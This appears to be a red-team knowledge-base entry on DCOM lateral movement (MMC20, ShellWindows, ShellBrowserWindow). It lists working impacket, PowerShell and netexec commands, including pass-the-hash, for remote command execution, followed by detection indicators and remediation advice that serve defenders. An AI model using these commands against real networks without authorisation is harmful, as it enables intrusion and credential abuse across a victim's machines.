---
id: LM-DCOM-EXEC
title: "DCOM Lateral Execution (MMC20 / ShellWindows)"
category: lateral-movement
attack: ["T1021.003"]
platforms: ["windows", "ad"]
tags: ["dcom", "mmc20", "shellwindows", "impacket", "com"]
tools: ["impacket", "powershell", "netexec"]
risk: medium
---
# DCOM Lateral Execution (MMC20 / ShellWindows)

> **ATT&CK:** T1021.003 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

Distributed COM (DCOM) lateral execution instantiates a remote COM object that exposes a method capable of running commands, executing code over RPC (TCP 135 plus dynamic high ports) without creating a service or scheduled task. Classic objects are MMC20.Application (ExecuteShellCommand), ShellWindows and ShellBrowserWindow (Document.Application.ShellExecute), and Office apps (Excel.Application). It requires local-admin rights on the target and reachable DCOM. Red teams favor it because it is quieter than PsExec (LM-PSEXEC-SMB) — no dropped binary and no service-install event.

## Commands

```bash
# Semi-interactive shell over DCOM using the ShellWindows object (Impacket's default).
impacket-dcomexec -object ShellWindows <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET>
# Pass-the-Hash variant selecting the MMC20.Application object explicitly.
impacket-dcomexec -object MMC20 -hashes :<HASH> <DOMAIN>/<USER>@<TARGET>
# Native PowerShell from a foothold: instantiate MMC20.Application remotely and run a command via ExecuteShellCommand (args: command, dir, params, windowstate).
$d=[Activator]::CreateInstance([Type]::GetTypeFromProgID("MMC20.Application","<TARGET>"))
$d.Document.ActiveView.ExecuteShellCommand("C:\Windows\System32\cmd.exe",$null,"/c <COMMAND>","7")
# ShellWindows object (CLSID 9BA05972-...; no ProgID) — invoke Document.Application.ShellExecute to run the command.
$s=[Activator]::CreateInstance([Type]::GetTypeFromCLSID("9BA05972-F6A8-11CF-A442-00A0C90A8F39","<TARGET>"))
$i=$s.Item()
$i.Document.Application.ShellExecute("cmd.exe","/c <COMMAND>","C:\Windows\System32",$null,0)
# ShellBrowserWindow variant (single-object; same ShellExecute method) — useful where ShellWindows is restricted.
[Activator]::CreateInstance([Type]::GetTypeFromCLSID("C08AFD90-F2A1-11D1-8455-00A0C91F3880","<TARGET>")).Document.Application.ShellExecute("cmd.exe","/c <COMMAND>","C:\Windows\System32",$null,0)
# One-shot command execution via NetExec's DCOM/MMC20 method (mmcexec).
netexec smb <TARGET> -u <USER> -H <HASH> --exec-method mmcexec -x "whoami"
```

## Detection & OPSEC

DCOM exec authenticates and activates over RPC — the endpoint mapper on TCP 135 plus a dynamic port (49152+). The target logs Security 4624 logon type 3 (network) for the auth and 4688 process creation showing the COM host process spawning the payload: mmc.exe->cmd.exe for MMC20, explorer.exe or a COM surrogate (DllHost.exe) ->cmd.exe for ShellWindows/ShellBrowserWindow. That parent/child pair (mmc.exe, explorer.exe, or an Office app launching cmd.exe/powershell.exe) is the single strongest behavioral indicator and is well-covered by EDR and Sysmon (Event ID 1 process-create, 3 network). DistributedCOM activation can also surface in the System log (DCOM 10028/10036). It is quieter than PsExec/atexec — no service (no 7045) and no scheduled task — but the COM-host-spawns-shell anomaly is reliable where process lineage is monitored.

## Remediation

Harden DCOM launch/activation permissions via Component Services (dcomcnfg) and apply Microsoft's DCOM hardening (KB5004442) to require packet-integrity authentication. Block RPC/DCOM (TCP 135 and the dynamic ephemeral range) between workstations with host firewalls and network segmentation so peer-to-peer DCOM is not possible. Enforce LAPS and a tiered-admin model so a reused local-admin credential (required for DCOM exec) cannot run fleet-wide. Deploy EDR/Sysmon rules that alert on COM host processes (mmc.exe, explorer.exe, DllHost.exe/COM surrogate, Office apps) spawning cmd.exe/powershell.exe, and audit 4688 for those parent-child pairs and DistributedCOM activation events.

## References

- https://attack.mitre.org/techniques/T1021/003/
- https://www.thehacker.recipes/ad/movement/dcom
- https://github.com/fortra/impacket

